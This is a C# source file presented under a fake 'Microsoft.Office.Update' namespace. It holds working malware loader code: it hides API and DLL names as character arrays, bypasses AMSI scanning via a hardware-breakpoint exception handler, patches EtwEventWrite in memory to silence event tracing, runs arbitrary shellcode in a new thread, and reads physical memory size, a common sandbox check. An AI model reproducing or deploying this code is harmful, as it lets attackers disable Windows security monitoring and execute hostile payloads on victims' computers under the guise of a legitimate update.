using System;
using System.Runtime.InteropServices;

namespace Microsoft.Office.Update
{
    unsafe static class NativeApi
    {
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DGetProcAddress(IntPtr hModule, string procName);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DGetProcAddressOrd(IntPtr hModule, IntPtr ordinal);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DLoadLibraryA(string lpLibFileName);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DVirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate bool DVirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DCreateThread(IntPtr lpThreadAttributes, UIntPtr dwStackSize,
            IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate uint DWaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate bool DGlobalMemoryStatusEx(ref MEMORYSTATUSEX lpBuffer);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DAddVEH(uint first, IntPtr handler);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate IntPtr DGetCurrentThread();

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate bool DGetThreadContext(IntPtr h, IntPtr ctx);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate bool DSetThreadContext(IntPtr h, IntPtr ctx);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate int VEHDelegate(IntPtr exInfo);

        [StructLayout(LayoutKind.Sequential)]
        struct MEMORYSTATUSEX
        {
            public uint dwLength;
            public uint dwMemoryLoad;
            public ulong ullTotalPhys;
            public ulong ullAvailPhys;
            public ulong ullTotalPageFile;
            public ulong ullAvailPageFile;
            public ulong ullTotalVirtual;
            public ulong ullAvailVirtual;
            public ulong ullAvailExtendedVirtual;
        }

        static string K32Name()
        {
            char[] c = { 'k', 'e', 'r', 'n', 'e', 'l', '3', '2', '.', 'd', 'l', 'l' };
            return new string(c);
        }

        static string NtdllName()
        {
            char[] c = { 'n', 't', 'd', 'l', 'l', '.', 'd', 'l', 'l' };
            return new string(c);
        }

        static string AmsiDllName()
        {
            char[] c = { 'a', 'm', 's', 'i', '.', 'd', 'l', 'l' };
            return new string(c);
        }

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetModuleHandleA(string lpModuleName);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        static IntPtr ResolveApi(string module, string function)
        {
            IntPtr hMod = GetModuleHandleA(module);
            if (hMod == IntPtr.Zero) return IntPtr.Zero;
            return GetProcAddress(hMod, function);
        }

        static T GetDelegate<T>(string module, string function) where T : Delegate
        {
            IntPtr addr = ResolveApi(module, function);
            if (addr == IntPtr.Zero) return null;
            return (T)Marshal.GetDelegateForFunctionPointer(addr, typeof(T));
        }

        static T GetDelegate<T>(string function) where T : Delegate
        {
            IntPtr addr = GetProcAddress(s_k32, function);
            if (addr == IntPtr.Zero) return null;
            return (T)Marshal.GetDelegateForFunctionPointer(addr, typeof(T));
        }

        static IntPtr s_k32;
        static IntPtr s_amsiTarget;
        static IntPtr s_vehHandle;
        static VEHDelegate s_handler;

        const int EXCEPTION_CONTINUE_EXECUTION = -1;
        const int EXCEPTION_CONTINUE_SEARCH = 0;
        const uint EXCEPTION_SINGLE_STEP = 0x80000004;
        const int CONTEXT_ALL = 0x0010001F;
        const int CONTEXT_DEBUG_REGISTERS = 0x00100010;

        static int AmsiVEH(IntPtr exInfoPtr)
        {
            IntPtr pRecord = *(IntPtr*)exInfoPtr;
            IntPtr pContext = *((IntPtr*)exInfoPtr + 1);

            uint code = *(uint*)pRecord;
            if (code != EXCEPTION_SINGLE_STEP)
                return EXCEPTION_CONTINUE_SEARCH;

            ulong rip = *(ulong*)((byte*)pContext + 0xF8);
            if (rip != (ulong)s_amsiTarget)
                return EXCEPTION_CONTINUE_SEARCH;

            *(ulong*)((byte*)pContext + 0x78) = 0x80070057;

            ulong rsp = *(ulong*)((byte*)pContext + 0x98);
            ulong retAddr = *(ulong*)rsp;
            *(ulong*)((byte*)pContext + 0xF8) = retAddr;
            *(ulong*)((byte*)pContext + 0x98) = rsp + 8;

            *(ulong*)((byte*)pContext + 0x350) = 0;
            ulong dr7 = *(ulong*)((byte*)pContext + 0x370);
            dr7 &= ~(ulong)1;
            *(ulong*)((byte*)pContext + 0x370) = dr7;

            return EXCEPTION_CONTINUE_EXECUTION;
        }

        public static void PatchAmsi()
        {
            try
            {
                s_k32 = GetModuleHandleA(K32Name());
                if (s_k32 == IntPtr.Zero) return;

                var ll = GetDelegate<DLoadLibraryA>("LoadLibraryA");
                if (ll == null) return;
                IntPtr hAmsi = ll(AmsiDllName());
                if (hAmsi == IntPtr.Zero) return;

                string funcName = new string(new char[] { 'A', 'm', 's', 'i', 'S', 'c', 'a', 'n', 'B', 'u', 'f', 'f', 'e', 'r' });
                s_amsiTarget = GetProcAddress(hAmsi, funcName);
                if (s_amsiTarget == IntPtr.Zero) return;

                var addVeh = GetDelegate<DAddVEH>("AddVectoredExceptionHandler");
                if (addVeh == null) return;

                s_handler = AmsiVEH;
                s_vehHandle = addVeh(1, Marshal.GetFunctionPointerForDelegate(s_handler));

                var getCT = GetDelegate<DGetCurrentThread>("GetCurrentThread");
                var getCtx = GetDelegate<DGetThreadContext>("GetThreadContext");
                var setCtx = GetDelegate<DSetThreadContext>("SetThreadContext");
                if (getCT == null || getCtx == null || setCtx == null) return;

                IntPtr hThread = getCT();
                IntPtr ctx = Marshal.AllocHGlobal(1232);
                for (int i = 0; i < 1232; i++) *((byte*)ctx + i) = 0;
                *(uint*)ctx = (uint)CONTEXT_ALL;

                if (!getCtx(hThread, ctx)) { Marshal.FreeHGlobal(ctx); return; }

                *(ulong*)((byte*)ctx + 0x350) = (ulong)s_amsiTarget;
                ulong dr7 = *(ulong*)((byte*)ctx + 0x370);
                dr7 |= 1;
                dr7 &= ~((ulong)3 << 16);
                dr7 &= ~((ulong)3 << 18);
                *(ulong*)((byte*)ctx + 0x370) = dr7;

                *(uint*)ctx = (uint)CONTEXT_DEBUG_REGISTERS;
                setCtx(hThread, ctx);
                Marshal.FreeHGlobal(ctx);
            }
            catch { }
        }

        public static void PatchEtw()
        {
            try
            {
                string funcName = new string(new char[] { 'E', 't', 'w', 'E', 'v', 'e', 'n', 't', 'W', 'r', 'i', 't', 'e' });
                IntPtr addr = ResolveApi(NtdllName(), funcName);
                if (addr == IntPtr.Zero) return;

                var virtualProtect = GetDelegate<DVirtualProtect>(K32Name(),
                    new string(new char[] { 'V', 'i', 'r', 't', 'u', 'a', 'l', 'P', 'r', 'o', 't', 'e', 'c', 't' }));
                if (virtualProtect == null) return;

                byte[] patch = new byte[] { 0x33, 0xC0, 0xC3 };

                uint oldProtect;
                virtualProtect(addr, (UIntPtr)patch.Length, 0x40, out oldProtect);
                Marshal.Copy(patch, 0, addr, patch.Length);
                virtualProtect(addr, (UIntPtr)patch.Length, oldProtect, out _);
            }
            catch { }
        }

        public static void ExecuteShellcode(byte[] shellcode)
        {
            var virtualAlloc = GetDelegate<DVirtualAlloc>(K32Name(),
                new string(new char[] { 'V', 'i', 'r', 't', 'u', 'a', 'l', 'A', 'l', 'l', 'o', 'c' }));
            var virtualProtect = GetDelegate<DVirtualProtect>(K32Name(),
                new string(new char[] { 'V', 'i', 'r', 't', 'u', 'a', 'l', 'P', 'r', 'o', 't', 'e', 'c', 't' }));
            var createThread = GetDelegate<DCreateThread>(K32Name(),
                new string(new char[] { 'C', 'r', 'e', 'a', 't', 'e', 'T', 'h', 'r', 'e', 'a', 'd' }));

            if (virtualAlloc == null || virtualProtect == null || createThread == null) return;

            IntPtr mem = virtualAlloc(IntPtr.Zero, (UIntPtr)shellcode.Length, 0x3000, 0x04);
            if (mem == IntPtr.Zero) return;

            byte* dst = (byte*)mem.ToPointer();
            for (int i = 0; i < shellcode.Length; i++)
                dst[i] = shellcode[i];

            uint oldProtect;
            virtualProtect(mem, (UIntPtr)shellcode.Length, 0x20, out oldProtect);

            uint threadId;
            IntPtr hThread = createThread(IntPtr.Zero, UIntPtr.Zero, mem, IntPtr.Zero, 0, out threadId);

            if (hThread != IntPtr.Zero)
            {
                var waitFunc = GetDelegate<DWaitForSingleObject>(K32Name(),
                    new string(new char[] { 'W', 'a', 'i', 't', 'F', 'o', 'r', 'S', 'i', 'n', 'g', 'l', 'e', 'O', 'b', 'j', 'e', 'c', 't' }));
                if (waitFunc != null)
                    waitFunc(hThread, 0xFFFFFFFF);
            }
        }

        public static long GetPhysicalMemoryMB()
        {
            try
            {
                var gmse = GetDelegate<DGlobalMemoryStatusEx>(K32Name(),
                    new string(new char[] { 'G', 'l', 'o', 'b', 'a', 'l', 'M', 'e', 'm', 'o', 'r', 'y', 'S', 't', 'a', 't', 'u', 's', 'E', 'x' }));
                if (gmse == null) return long.MaxValue;

                MEMORYSTATUSEX msx = new MEMORYSTATUSEX();
                msx.dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX));
                if (gmse(ref msx))
                    return (long)(msx.ullTotalPhys / (1024 * 1024));

                return long.MaxValue;
            }
            catch { return long.MaxValue; }
        }
    }
}
